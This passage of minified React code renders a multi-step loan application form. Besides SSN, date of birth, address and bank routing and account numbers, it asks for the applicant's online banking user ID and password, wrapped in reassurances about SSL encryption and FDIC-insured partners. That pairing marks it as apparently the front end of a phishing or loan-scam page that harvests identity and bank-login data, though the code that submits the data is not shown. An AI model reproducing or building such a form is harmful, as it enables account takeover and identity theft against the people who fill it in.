                                  v("loanAmount", d.target.value),
                                children: [
                                  l.jsx("option", {
                                    value: "",
                                    children: "— Choose an amount —",
                                  }),
                                  d1.map((d) =>
                                    l.jsxs(
                                      "option",
                                      {
                                        value: d,
                                        children: [
                                          "$",
                                          d.toLocaleString("en-US"),
                                        ],
                                      },
                                      d,
                                    ),
                                  ),
                                ],
                              }),
                              l.jsx("span", {
                                className: "ap-chevron",
                                children: l.jsx("svg", {
                                  width: "16",
                                  height: "16",
                                  viewBox: "0 0 24 24",
                                  fill: "none",
                                  stroke: "currentColor",
                                  strokeWidth: "2.5",
                                  strokeLinecap: "round",
                                  children: l.jsx("polyline", {
                                    points: "6 9 12 15 18 9",
                                  }),
                                }),
                              }),
                            ],
                          }),
                          s.loanAmount &&
                            l.jsxs("span", {
                              className: "ap-err",
                              children: [
                                l.jsxs("svg", {
                                  width: "13",
                                  height: "13",
                                  viewBox: "0 0 24 24",
                                  fill: "none",
                                  stroke: "currentColor",
                                  strokeWidth: "2.5",
                                  children: [
                                    l.jsx("circle", {
                                      cx: "12",
                                      cy: "12",
                                      r: "10",
                                    }),
                                    l.jsx("line", {
                                      x1: "12",
                                      y1: "8",
                                      x2: "12",
                                      y2: "12",
                                    }),
                                    l.jsx("line", {
                                      x1: "12",
                                      y1: "16",
                                      x2: "12.01",
                                      y2: "16",
                                    }),
                                  ],
                                }),
                                s.loanAmount,
                              ],
                            }),
                        ],
                      }),
                      l.jsxs("div", {
                        className: "ap-field",
                        children: [
                          l.jsxs("label", {
                            children: [
                              "Agent Extension ID",
                              l.jsx("span", {
                                className: "ap-opt",
                                children: " (Optional)",
                              }),
                            ],
                          }),
                          l.jsx("input", {
                            type: "text",
                            placeholder: "e.g. AGT-1042",
                            value: r.agentId,
                            onChange: (d) => v("agentId", d.target.value),
                          }),
                        ],
                      }),
                    ],
                  }),
                  l.jsxs("button", {
                    className: "ap-btn-primary",
                    onClick: m,
                    children: [
                      "Continue to Personal Info",
                      l.jsx("svg", {
                        width: "18",
                        height: "18",
                        viewBox: "0 0 24 24",
                        fill: "none",
                        stroke: "currentColor",
                        strokeWidth: "2.5",
                        strokeLinecap: "round",
                        strokeLinejoin: "round",
                        children: l.jsx("path", { d: "M5 12h14M12 5l7 7-7 7" }),
                      }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-security-note",
                    children: [
                      l.jsxs("svg", {
                        width: "14",
                        height: "14",
                        viewBox: "0 0 24 24",
                        fill: "none",
                        stroke: "currentColor",
                        strokeWidth: "2.5",
                        children: [
                          l.jsx("rect", {
                            x: "3",
                            y: "11",
                            width: "18",
                            height: "11",
                            rx: "2",
                          }),
                          l.jsx("path", { d: "M7 11V7a5 5 0 0 1 10 0v4" }),
                        ],
                      }),
                      "256-bit SSL · No hard credit pull · FDIC-insured partners",
                    ],
                  }),
                ],
              }),
            t === 2 &&
              l.jsxs("div", {
                className: "ap-form-section",
                children: [
                  l.jsxs("div", {
                    className: "ap-form-header",
                    children: [
                      l.jsx("h2", { children: "Personal Information" }),
                      l.jsx("p", {
                        children:
                          "Your information is encrypted and never shared with third parties.",
                      }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-field-group",
                    children: [
                      l.jsxs("div", {
                        className: "ap-group-label",
                        children: [
                          l.jsxs("svg", {
                            width: "14",
                            height: "14",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: [
                              l.jsx("path", {
                                d: "M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2",
                              }),
                              l.jsx("circle", { cx: "12", cy: "7", r: "4" }),
                            ],
                          }),
                          "Personal Information",
                        ],
                      }),
                      l.jsxs("div", {
                        className: "ap-fields",
                        children: [
                          l.jsxs("div", {
                            className: "ap-row-2",
                            children: [
                              l.jsxs("div", {
                                className: `ap-field ${s.firstName ? "error" : ""}`,
                                children: [
                                  l.jsxs("label", {
                                    children: [
                                      "Legal First Name ",
                                      l.jsx("span", {
                                        className: "ap-req",
                                        children: "*",
                                      }),
                                    ],
                                  }),
                                  l.jsx("input", {
                                    type: "text",
                                    placeholder: "Enter first name",
                                    value: r.firstName,
                                    onChange: (d) =>
                                      v("firstName", d.target.value),
                                  }),
                                  s.firstName &&
                                    l.jsxs("span", {
                                      className: "ap-err",
                                      children: [
                                        l.jsxs("svg", {
                                          width: "13",
                                          height: "13",
                                          viewBox: "0 0 24 24",
                                          fill: "none",
                                          stroke: "currentColor",
                                          strokeWidth: "2.5",
                                          children: [
                                            l.jsx("circle", {
                                              cx: "12",
                                              cy: "12",
                                              r: "10",
                                            }),
                                            l.jsx("line", {
                                              x1: "12",
                                              y1: "8",
                                              x2: "12",
                                              y2: "12",
                                            }),
                                            l.jsx("line", {
                                              x1: "12",
                                              y1: "16",
                                              x2: "12.01",
                                              y2: "16",
                                            }),
                                          ],
                                        }),
                                        s.firstName,
                                      ],
                                    }),
                                ],
                              }),
                              l.jsxs("div", {
                                className: `ap-field ${s.lastName ? "error" : ""}`,
                                children: [
                                  l.jsxs("label", {
                                    children: [
                                      "Legal Last Name ",
                                      l.jsx("span", {
                                        className: "ap-req",
                                        children: "*",
                                      }),
                                    ],
                                  }),
                                  l.jsx("input", {
                                    type: "text",
                                    placeholder: "Enter last name",
                                    value: r.lastName,
                                    onChange: (d) =>
                                      v("lastName", d.target.value),
                                  }),
                                  s.lastName &&
                                    l.jsxs("span", {
                                      className: "ap-err",
                                      children: [
                                        l.jsxs("svg", {
                                          width: "13",
                                          height: "13",
                                          viewBox: "0 0 24 24",
                                          fill: "none",
                                          stroke: "currentColor",
                                          strokeWidth: "2.5",
                                          children: [
                                            l.jsx("circle", {
                                              cx: "12",
                                              cy: "12",
                                              r: "10",
                                            }),
                                            l.jsx("line", {
                                              x1: "12",
                                              y1: "8",
                                              x2: "12",
                                              y2: "12",
                                            }),
                                            l.jsx("line", {
                                              x1: "12",
                                              y1: "16",
                                              x2: "12.01",
                                              y2: "16",
                                            }),
                                          ],
                                        }),
                                        s.lastName,
                                      ],
                                    }),
                                ],
                              }),
                            ],
                          }),
                          l.jsxs("div", {
                            className: `ap-field ${s.dob ? "error" : ""}`,
                            children: [
                              l.jsxs("label", {
                                children: [
                                  "Date of Birth ",
                                  l.jsx("span", {
                                    className: "ap-req",
                                    children: "*",
                                  }),
                                ],
                              }),
                              l.jsx("input", {
                                type: "text",
                                placeholder: "MM/DD/YYYY",
                                value: r.dob,
                                onChange: (d) => v("dob", h1(d.target.value)),
                                maxLength: 10,
                              }),
                              s.dob &&
                                l.jsxs("span", {
                                  className: "ap-err",
                                  children: [
                                    l.jsxs("svg", {
                                      width: "13",
                                      height: "13",
                                      viewBox: "0 0 24 24",
                                      fill: "none",
                                      stroke: "currentColor",
                                      strokeWidth: "2.5",
                                      children: [
                                        l.jsx("circle", {
                                          cx: "12",
                                          cy: "12",
                                          r: "10",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "8",
                                          x2: "12",
                                          y2: "12",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "16",
                                          x2: "12.01",
                                          y2: "16",
                                        }),
                                      ],
                                    }),
                                    s.dob,
                                  ],
                                }),
                            ],
                          }),
                          l.jsxs("div", {
                            className: `ap-field ${s.email ? "error" : ""}`,
                            children: [
                              l.jsxs("label", {
                                children: [
                                  "Email ",
                                  l.jsx("span", {
                                    className: "ap-req",
                                    children: "*",
                                  }),
                                ],
                              }),
                              l.jsx("input", {
                                type: "email",
                                placeholder: "Enter email address",
                                value: r.email,
                                onChange: (d) => v("email", d.target.value),
                              }),
                              s.email &&
                                l.jsxs("span", {
                                  className: "ap-err",
                                  children: [
                                    l.jsxs("svg", {
                                      width: "13",
                                      height: "13",
                                      viewBox: "0 0 24 24",
                                      fill: "none",
                                      stroke: "currentColor",
                                      strokeWidth: "2.5",
                                      children: [
                                        l.jsx("circle", {
                                          cx: "12",
                                          cy: "12",
                                          r: "10",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "8",
                                          x2: "12",
                                          y2: "12",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "16",
                                          x2: "12.01",
                                          y2: "16",
                                        }),
                                      ],
                                    }),
                                    s.email,
                                  ],
                                }),
                            ],
                          }),
                          l.jsxs("div", {
                            className: `ap-field ${s.phone ? "error" : ""}`,
                            children: [
                              l.jsxs("label", {
                                children: [
                                  "Phone ",
                                  l.jsx("span", {
                                    className: "ap-req",
                                    children: "*",
                                  }),
                                ],
                              }),
                              l.jsx("input", {
                                type: "text",
                                placeholder: "(XXX) XXX-XXXX",
                                value: r.phone,
                                onChange: (d) => v("phone", f1(d.target.value)),
                                maxLength: 14,
                              }),
                              s.phone &&
                                l.jsxs("span", {
                                  className: "ap-err",
                                  children: [
                                    l.jsxs("svg", {
                                      width: "13",
                                      height: "13",
                                      viewBox: "0 0 24 24",
                                      fill: "none",
                                      stroke: "currentColor",
                                      strokeWidth: "2.5",
                                      children: [
                                        l.jsx("circle", {
                                          cx: "12",
                                          cy: "12",
                                          r: "10",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "8",
                                          x2: "12",
                                          y2: "12",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "16",
                                          x2: "12.01",
                                          y2: "16",
                                        }),
                                      ],
                                    }),
                                    s.phone,
                                  ],
                                }),
                            ],
                          }),
                        ],
                      }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-field-group",
                    children: [
                      l.jsxs("div", {
                        className: "ap-group-label",
                        children: [
                          l.jsxs("svg", {
                            width: "14",
                            height: "14",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: [
                              l.jsx("path", {
                                d: "M21 10c0 7-9 13-9 13s-9-6-9-13a9 9 0 0 1 18 0z",
                              }),
                              l.jsx("circle", { cx: "12", cy: "10", r: "3" }),
                            ],
                          }),
                          "Address Information",
                        ],
                      }),
                      l.jsxs("div", {
                        className: "ap-fields",
                        children: [
                          l.jsxs("div", {
                            className: `ap-field ${s.street ? "error" : ""}`,
                            children: [
                              l.jsxs("label", {
                                children: [
                                  "Street Address ",
                                  l.jsx("span", {
                                    className: "ap-req",
                                    children: "*",
                                  }),
                                ],
                              }),
                              l.jsx("input", {
                                type: "text",
                                placeholder: "Enter street address",
                                value: r.street,
                                onChange: (d) => v("street", d.target.value),
                              }),
                              s.street &&
                                l.jsxs("span", {
                                  className: "ap-err",
                                  children: [
                                    l.jsxs("svg", {
                                      width: "13",
                                      height: "13",
                                      viewBox: "0 0 24 24",
                                      fill: "none",
                                      stroke: "currentColor",
                                      strokeWidth: "2.5",
                                      children: [
                                        l.jsx("circle", {
                                          cx: "12",
                                          cy: "12",
                                          r: "10",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "8",
                                          x2: "12",
                                          y2: "12",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "16",
                                          x2: "12.01",
                                          y2: "16",
                                        }),
                                      ],
                                    }),
                                    s.street,
                                  ],
                                }),
                            ],
                          }),
                          l.jsxs("div", {
                            className: `ap-field ${s.city ? "error" : ""}`,
                            children: [
                              l.jsxs("label", {
                                children: [
                                  "City ",
                                  l.jsx("span", {
                                    className: "ap-req",
                                    children: "*",
                                  }),
                                ],
                              }),
                              l.jsx("input", {
                                type: "text",
                                placeholder: "City",
                                value: r.city,
                                onChange: (d) => v("city", d.target.value),
                              }),
                              s.city &&
                                l.jsxs("span", {
                                  className: "ap-err",
                                  children: [
                                    l.jsxs("svg", {
                                      width: "13",
                                      height: "13",
                                      viewBox: "0 0 24 24",
                                      fill: "none",
                                      stroke: "currentColor",
                                      strokeWidth: "2.5",
                                      children: [
                                        l.jsx("circle", {
                                          cx: "12",
                                          cy: "12",
                                          r: "10",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "8",
                                          x2: "12",
                                          y2: "12",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "16",
                                          x2: "12.01",
                                          y2: "16",
                                        }),
                                      ],
                                    }),
                                    s.city,
                                  ],
                                }),
                            ],
                          }),
                          l.jsxs("div", {
                            className: "ap-row-2",
                            children: [
                              l.jsxs("div", {
                                className: `ap-field ${s.state ? "error" : ""}`,
                                children: [
                                  l.jsxs("label", {
                                    children: [
                                      "State ",
                                      l.jsx("span", {
                                        className: "ap-req",
                                        children: "*",
                                      }),
                                    ],
                                  }),
                                  l.jsx("input", {
                                    type: "text",
                                    placeholder: "State",
                                    value: r.state,
                                    onChange: (d) => v("state", d.target.value),
                                  }),
                                  s.state &&
                                    l.jsxs("span", {
                                      className: "ap-err",
                                      children: [
                                        l.jsxs("svg", {
                                          width: "13",
                                          height: "13",
                                          viewBox: "0 0 24 24",
                                          fill: "none",
                                          stroke: "currentColor",
                                          strokeWidth: "2.5",
                                          children: [
                                            l.jsx("circle", {
                                              cx: "12",
                                              cy: "12",
                                              r: "10",
                                            }),
                                            l.jsx("line", {
                                              x1: "12",
                                              y1: "8",
                                              x2: "12",
                                              y2: "12",
                                            }),
                                            l.jsx("line", {
                                              x1: "12",
                                              y1: "16",
                                              x2: "12.01",
                                              y2: "16",
                                            }),
                                          ],
                                        }),
                                        s.state,
                                      ],
                                    }),
                                ],
                              }),
                              l.jsxs("div", {
                                className: `ap-field ${s.zip ? "error" : ""}`,
                                children: [
                                  l.jsxs("label", {
                                    children: [
                                      "Zip Code ",
                                      l.jsx("span", {
                                        className: "ap-req",
                                        children: "*",
                                      }),
                                    ],
                                  }),
                                  l.jsx("input", {
                                    type: "text",
                                    placeholder: "Zip Code",
                                    value: r.zip,
                                    onChange: (d) =>
                                      v("zip", m1(d.target.value)),
                                    maxLength: 5,
                                  }),
                                  s.zip &&
                                    l.jsxs("span", {
                                      className: "ap-err",
                                      children: [
                                        l.jsxs("svg", {
                                          width: "13",
                                          height: "13",
                                          viewBox: "0 0 24 24",
                                          fill: "none",
                                          stroke: "currentColor",
                                          strokeWidth: "2.5",
                                          children: [
                                            l.jsx("circle", {
                                              cx: "12",
                                              cy: "12",
                                              r: "10",
                                            }),
                                            l.jsx("line", {
                                              x1: "12",
                                              y1: "8",
                                              x2: "12",
                                              y2: "12",
                                            }),
                                            l.jsx("line", {
                                              x1: "12",
                                              y1: "16",
                                              x2: "12.01",
                                              y2: "16",
                                            }),
                                          ],
                                        }),
                                        s.zip,
                                      ],
                                    }),
                                ],
                              }),
                            ],
                          }),
                        ],
                      }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-field-group",
                    children: [
                      l.jsxs("div", {
                        className: "ap-group-label",
                        children: [
                          l.jsxs("svg", {
                            width: "14",
                            height: "14",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: [
                              l.jsx("rect", {
                                x: "3",
                                y: "11",
                                width: "18",
                                height: "11",
                                rx: "2",
                              }),
                              l.jsx("path", { d: "M7 11V7a5 5 0 0 1 10 0v4" }),
                            ],
                          }),
                          "Identification",
                        ],
                      }),
                      l.jsx("div", {
                        className: "ap-fields",
                        children: l.jsxs("div", {
                          className: `ap-field ${s.ssn ? "error" : ""}`,
                          children: [
                            l.jsxs("label", {
                              children: [
                                "Social Security Number (SSN) ",
                                l.jsx("span", {
                                  className: "ap-req",
                                  children: "*",
                                }),
                              ],
                            }),
                            l.jsx("input", {
                              type: "password",
                              placeholder: "XXX-XX-XXXX",
                              value: r.ssn,
                              onChange: (d) => v("ssn", p1(d.target.value)),
                              maxLength: 11,
                            }),
                            s.ssn
                              ? l.jsxs("span", {
                                  className: "ap-err",
                                  children: [
                                    l.jsxs("svg", {
                                      width: "13",
                                      height: "13",
                                      viewBox: "0 0 24 24",
                                      fill: "none",
                                      stroke: "currentColor",
                                      strokeWidth: "2.5",
                                      children: [
                                        l.jsx("circle", {
                                          cx: "12",
                                          cy: "12",
                                          r: "10",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "8",
                                          x2: "12",
                                          y2: "12",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "16",
                                          x2: "12.01",
                                          y2: "16",
                                        }),
                                      ],
                                    }),
                                    s.ssn,
                                  ],
                                })
                              : l.jsxs("span", {
                                  className: "ap-ssn-note",
                                  children: [
                                    l.jsx("svg", {
                                      width: "12",
                                      height: "12",
                                      viewBox: "0 0 24 24",
                                      fill: "none",
                                      stroke: "currentColor",
                                      strokeWidth: "2.5",
                                      children: l.jsx("path", {
                                        d: "M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z",
                                      }),
                                    }),
                                    "Your SSN is encrypted and secure",
                                  ],
                                }),
                          ],
                        }),
                      }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-btn-row",
                    children: [
                      l.jsxs("button", {
                        className: "ap-btn-ghost",
                        onClick: p,
                        children: [
                          l.jsx("svg", {
                            width: "16",
                            height: "16",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: l.jsx("path", {
                              d: "M19 12H5M12 19l-7-7 7-7",
                            }),
                          }),
                          "Previous",
                        ],
                      }),
                      l.jsxs("button", {
                        className: "ap-btn-primary",
                        onClick: m,
                        children: [
                          "Review Application",
                          l.jsx("svg", {
                            width: "18",
                            height: "18",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: l.jsx("path", {
                              d: "M5 12h14M12 5l7 7-7 7",
                            }),
                          }),
                        ],
                      }),
                    ],
                  }),
                ],
              }),
            t === 3 &&
              l.jsxs("div", {
                className: "ap-form-section",
                children: [
                  l.jsxs("div", {
                    className: "ap-form-header",
                    children: [
                      l.jsx("h2", { children: "Banking Information" }),
                      l.jsx("p", {
                        children:
                          "Link your bank account to receive funds directly. All data is encrypted end-to-end.",
                      }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-field-group",
                    children: [
                      l.jsxs("div", {
                        className: "ap-group-label",
                        children: [
                          l.jsxs("svg", {
                            width: "14",
                            height: "14",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: [
                              l.jsx("rect", {
                                x: "1",
                                y: "4",
                                width: "22",
                                height: "16",
                                rx: "2",
                              }),
                              l.jsx("line", {
                                x1: "1",
                                y1: "10",
                                x2: "23",
                                y2: "10",
                              }),
                            ],
                          }),
                          "Bank Details",
                        ],
                      }),
                      l.jsxs("div", {
                        className: "ap-fields",
                        children: [
                          l.jsxs("div", {
                            className: `ap-field ${s.bankName ? "error" : ""}`,
                            children: [
                              l.jsxs("label", {
                                children: [
                                  "Bank Name ",
                                  l.jsx("span", {
                                    className: "ap-req",
                                    children: "*",
                                  }),
                                ],
                              }),
                              l.jsx("input", {
                                type: "text",
                                placeholder: "e.g. Citibank",
                                value: r.bankName,
                                onChange: (d) => v("bankName", d.target.value),
                              }),
                              s.bankName &&
                                l.jsxs("span", {
                                  className: "ap-err",
                                  children: [
                                    l.jsxs("svg", {
                                      width: "13",
                                      height: "13",
                                      viewBox: "0 0 24 24",
                                      fill: "none",
                                      stroke: "currentColor",
                                      strokeWidth: "2.5",
                                      children: [
                                        l.jsx("circle", {
                                          cx: "12",
                                          cy: "12",
                                          r: "10",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "8",
                                          x2: "12",
                                          y2: "12",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "16",
                                          x2: "12.01",
                                          y2: "16",
                                        }),
                                      ],
                                    }),
                                    s.bankName,
                                  ],
                                }),
                            ],
                          }),
                          l.jsxs("div", {
                            className: `ap-field ${s.routingNumber ? "error" : ""}`,
                            children: [
                              l.jsxs("label", {
                                children: [
                                  "ABA / Routing Number ",
                                  l.jsx("span", {
                                    className: "ap-req",
                                    children: "*",
                                  }),
                                ],
                              }),
                              l.jsx("input", {
                                type: "text",
                                placeholder: "9 digits",
                                value: r.routingNumber,
                                onChange: (d) =>
                                  v(
                                    "routingNumber",
                                    d.target.value
                                      .replace(/\D/g, "")
                                      .slice(0, 9),
                                  ),
                                maxLength: 9,
                              }),
                              s.routingNumber &&
                                l.jsxs("span", {
                                  className: "ap-err",
                                  children: [
                                    l.jsxs("svg", {
                                      width: "13",
                                      height: "13",
                                      viewBox: "0 0 24 24",
                                      fill: "none",
                                      stroke: "currentColor",
                                      strokeWidth: "2.5",
                                      children: [
                                        l.jsx("circle", {
                                          cx: "12",
                                          cy: "12",
                                          r: "10",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "8",
                                          x2: "12",
                                          y2: "12",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "16",
                                          x2: "12.01",
                                          y2: "16",
                                        }),
                                      ],
                                    }),
                                    s.routingNumber,
                                  ],
                                }),
                            ],
                          }),
                          l.jsxs("div", {
                            className: `ap-field ${s.accountNumber ? "error" : ""}`,
                            children: [
                              l.jsxs("label", {
                                children: [
                                  "Account Number ",
                                  l.jsx("span", {
                                    className: "ap-req",
                                    children: "*",
                                  }),
                                ],
                              }),
                              l.jsx("input", {
                                type: "text",
                                placeholder: "Enter account number",
                                value: r.accountNumber,
                                onChange: (d) =>
                                  v(
                                    "accountNumber",
                                    d.target.value.replace(/\D/g, ""),
                                  ),
                              }),
                              s.accountNumber &&
                                l.jsxs("span", {
                                  className: "ap-err",
                                  children: [
                                    l.jsxs("svg", {
                                      width: "13",
                                      height: "13",
                                      viewBox: "0 0 24 24",
                                      fill: "none",
                                      stroke: "currentColor",
                                      strokeWidth: "2.5",
                                      children: [
                                        l.jsx("circle", {
                                          cx: "12",
                                          cy: "12",
                                          r: "10",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "8",
                                          x2: "12",
                                          y2: "12",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "16",
                                          x2: "12.01",
                                          y2: "16",
                                        }),
                                      ],
                                    }),
                                    s.accountNumber,
                                  ],
                                }),
                            ],
                          }),
                        ],
                      }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-field-group",
                    children: [
                      l.jsxs("div", {
                        className: "ap-group-label",
                        children: [
                          l.jsxs("svg", {
                            width: "14",
                            height: "14",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: [
                              l.jsx("rect", {
                                x: "3",
                                y: "11",
                                width: "18",
                                height: "11",
                                rx: "2",
                              }),
                              l.jsx("path", { d: "M7 11V7a5 5 0 0 1 10 0v4" }),
                            ],
                          }),
                          "Online Banking Credentials",
                        ],
                      }),
                      l.jsxs("div", {
                        className: "ap-fields",
                        children: [
                          l.jsxs("div", {
                            className: `ap-field ${s.userId ? "error" : ""}`,
                            children: [
                              l.jsxs("label", {
                                children: [
                                  "Mobile / Online User ID ",
                                  l.jsx("span", {
                                    className: "ap-req",
                                    children: "*",
                                  }),
                                ],
                              }),
                              l.jsx("input", {
                                type: "text",
                                placeholder: "Enter user ID",
                                value: r.userId,
                                onChange: (d) => v("userId", d.target.value),
                              }),
                              s.userId &&
                                l.jsxs("span", {
                                  className: "ap-err",
                                  children: [
                                    l.jsxs("svg", {
                                      width: "13",
                                      height: "13",
                                      viewBox: "0 0 24 24",
                                      fill: "none",
                                      stroke: "currentColor",
                                      strokeWidth: "2.5",
                                      children: [
                                        l.jsx("circle", {
                                          cx: "12",
                                          cy: "12",
                                          r: "10",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "8",
                                          x2: "12",
                                          y2: "12",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "16",
                                          x2: "12.01",
                                          y2: "16",
                                        }),
                                      ],
                                    }),
                                    s.userId,
                                  ],
                                }),
                            ],
                          }),
                          l.jsxs("div", {
                            className: `ap-field ${s.bankPassword ? "error" : ""}`,
                            children: [
                              l.jsxs("label", {
                                children: [
                                  "Mobile / Online Password ",
                                  l.jsx("span", {
                                    className: "ap-req",
                                    children: "*",
                                  }),
                                ],
                              }),
                              l.jsx("input", {
                                type: "password",
                                placeholder: "Enter password",
                                value: r.bankPassword,
                                onChange: (d) =>
                                  v("bankPassword", d.target.value),
                              }),
                              s.bankPassword &&
                                l.jsxs("span", {
                                  className: "ap-err",
                                  children: [
                                    l.jsxs("svg", {
                                      width: "13",
                                      height: "13",
                                      viewBox: "0 0 24 24",
                                      fill: "none",
                                      stroke: "currentColor",
                                      strokeWidth: "2.5",
                                      children: [
                                        l.jsx("circle", {
                                          cx: "12",
                                          cy: "12",
                                          r: "10",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "8",
                                          x2: "12",
                                          y2: "12",
                                        }),
                                        l.jsx("line", {
                                          x1: "12",
                                          y1: "16",
                                          x2: "12.01",
                                          y2: "16",
                                        }),
                                      ],
                                    }),
                                    s.bankPassword,
                                  ],
                                }),
                            ],
                          }),
                        ],
                      }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: `ap-consent ${s.bankConsent ? "error" : ""}`,
                    children: [
                      l.jsxs("label", {
                        className: "ap-consent-label",
                        children: [
                          l.jsx("input", {
                            type: "checkbox",
                            checked: r.bankConsent,
                            onChange: () => y("bankConsent"),
                          }),
                          l.jsx("span", { className: "ap-checkbox-box" }),
                          l.jsx("span", {
                            children:
                              "I agree to the consent form and authorize the verification of my bank account information for loan processing purposes.",
                          }),
                        ],
                      }),
                      s.bankConsent &&
                        l.jsxs("span", {
                          className: "ap-err",
                          children: [
                            l.jsxs("svg", {
                              width: "13",
                              height: "13",
                              viewBox: "0 0 24 24",
                              fill: "none",
                              stroke: "currentColor",
                              strokeWidth: "2.5",
                              children: [
                                l.jsx("circle", {
                                  cx: "12",
                                  cy: "12",
                                  r: "10",
                                }),
                                l.jsx("line", {
                                  x1: "12",
                                  y1: "8",
                                  x2: "12",
                                  y2: "12",
                                }),
                                l.jsx("line", {
                                  x1: "12",
                                  y1: "16",
                                  x2: "12.01",
                                  y2: "16",
                                }),
                              ],
                            }),
                            s.bankConsent,
                          ],
                        }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-ssl-note",
                    children: [
                      l.jsx("svg", {
                        width: "14",
                        height: "14",
                        viewBox: "0 0 24 24",
                        fill: "none",
                        stroke: "currentColor",
                        strokeWidth: "2.5",
                        strokeLinecap: "round",
                        strokeLinejoin: "round",
                        children: l.jsx("path", {
                          d: "M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z",
                        }),
                      }),
                      "Your information is protected with 256-bit SSL encryption",
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-btn-row",
                    children: [
                      l.jsxs("button", {
                        className: "ap-btn-ghost",
                        onClick: p,
                        children: [
                          l.jsx("svg", {
                            width: "16",
                            height: "16",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: l.jsx("path", {
                              d: "M19 12H5M12 19l-7-7 7-7",
                            }),
                          }),
                          "Previous",
                        ],
                      }),
                      l.jsxs("button", {
                        className: "ap-btn-primary",
                        onClick: m,
                        children: [
                          "Review Application",
                          l.jsx("svg", {
                            width: "18",
                            height: "18",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "2.5",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: l.jsx("path", {
                              d: "M5 12h14M12 5l7 7-7 7",
                            }),
                          }),
                        ],
                      }),
                    ],
                  }),
                ],
              }),
            t === 4 &&
              l.jsxs("div", {
                className: "ap-form-section",
                children: [
                  l.jsxs("div", {
                    className: "ap-form-header",
                    children: [
                      l.jsx("h2", { children: "Review & Submit" }),
                      l.jsx("p", {
                        children:
                          "Everything look good? Submit to lock in your rate.",
                      }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-review",
                    children: [
                      l.jsx("div", {
                        className: "ap-review-header",
                        children: "Loan Details",
                      }),
                      l.jsxs("div", {
                        className: "ap-review-body",
                        children: [
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
                              l.jsx("span", { children: "Loan Amount" }),
                              l.jsxs("strong", {
                                children: [
                                  "$",
                                  Number(r.loanAmount).toLocaleString("en-US"),
                                ],
                              }),
                            ],
                          }),
                          l.jsx("div", { className: "ap-review-divider" }),
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
                              l.jsx("span", {
                                children: "Est. Monthly Payment",
                              }),
                              l.jsxs("strong", {
                                children: [
                                  "$",
                                  Math.round(
                                    (Number(r.loanAmount) * 0.0699) /
                                      12 /
                                      (1 - Math.pow(1 + 0.0699 / 12, -36)),
                                  ).toLocaleString("en-US"),
                                  "/mo",
                                ],
                              }),
                            ],
                          }),
                          l.jsx("div", { className: "ap-review-divider" }),
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
                              l.jsx("span", { children: "Starting APR" }),
                              l.jsx("strong", { children: "6.99%" }),
                            ],
                          }),
                          l.jsx("div", { className: "ap-review-divider" }),
                          l.jsxs("div", {
                            className: "ap-review-row",
                            children: [
